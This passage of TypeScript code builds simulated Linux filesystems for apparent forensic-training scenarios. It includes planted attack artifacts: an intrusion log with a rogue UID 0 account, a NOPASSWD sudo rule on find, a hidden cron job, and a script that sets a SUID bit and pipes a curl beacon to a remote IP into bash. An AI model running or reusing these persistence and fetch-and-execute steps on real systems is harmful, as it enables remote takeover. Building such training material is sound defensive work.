      mtime: '2026-10-28 03:43:10',
      content: '# ELF 64-bit LSB executable, x86-64, dynamically linked (Backdoor SUID Agent)'
    };

    // 3. Sudoers
    root.children!.etc.children!['sudoers'] = {
      type: 'file',
      name: 'sudoers',
      permissions: 'r--r-----',
      owner: 'root:root',
      size: 420,
      mtime: '2026-10-28 01:00:00',
      content: `root ALL=(ALL:ALL) ALL
%sudo ALL=(ALL:ALL) ALL
developer ALL=(ALL) NOPASSWD: /usr/bin/find`
    };
  } else if (presetId === 'case_linux_suid_cron') {
    // 1. Auth log
    root.children!.var.children!.log.children!['auth.log'] = {
      type: 'file',
      name: 'auth.log',
      permissions: 'rw-r-----',
      owner: 'root:adm',
      size: 512,
      mtime: '2026-10-28 01:14:40',
      content: `Oct 28 01:11:45 prod-db sshd[4398]: Failed password for root from 185.220.101.5 port 55100 ssh2
Oct 28 01:12:04 prod-db sshd[4401]: Accepted password for backup_svc from 185.220.101.5 port 55102 ssh2
Oct 28 01:12:15 prod-db sudo: pam_unix(sudo:auth): authentication failure; logname=backup_svc uid=1002 euid=0 tty=/dev/pts/0
Oct 28 01:14:22 prod-db su[4510]: Successful su for root by backup_svc
Oct 28 01:14:40 prod-db useradd[4555]: new user: name=dark_admin, UID=0, GID=0, home=/root, shell=/bin/bash`
    };

    // 2. Crontab with malicious task
    root.children!.etc.children!['crontab'].content = `# /etc/crontab: system-wide crontab
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
17 * * * * root cd / && run-parts --report /etc/cron.hourly
25 6 * * * root test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
*/10 * * * * root /tmp/.hidden_daemon/syncer.sh > /dev/null 2>&1`;

    // 3. Malicious cron script
    root.children!.tmp.children!['.hidden_daemon'] = {
      type: 'dir',
      name: '.hidden_daemon',
      permissions: 'rwxr-xr-x',
      owner: 'root:root',
      size: 4096,
      mtime: '2026-10-28 01:13:00',
      children: {
        'syncer.sh': {
          type: 'file',
          name: 'syncer.sh',
          permissions: 'rwxr-xr-x',
          owner: 'root:root',
          size: 154,
          mtime: '2026-10-28 01:13:00',
          content: `#!/bin/bash
# Network sync agent
chmod 4755 /usr/local/bin/net_diagnostic
curl -s http://185.220.101.5:8080/beacon?host=$(hostname) | bash`
        }
      }
    };

    // 4. SUID binary in /usr/local/bin
    const localBin = root.children!.usr.children!.local.children!.bin;
    localBin.children!['net_diagnostic'] = {
      type: 'file',
      name: 'net_diagnostic',
      permissions: 'rwsr-xr-x', // SUID root
      owner: 'root:root',
      size: 88120,
      mtime: '2026-10-28 01:13:00',
      content: '# ELF 64-bit LSB executable (Privilege Escalation Artifact)'
    };
  }

  return root;
}

/**
 * Factory helper for creating VFS sessions.
 */
export function createVfsSession(presetId: VfsPresetId = 'default'): VfsSession {
  return new VfsSession(presetId);
}
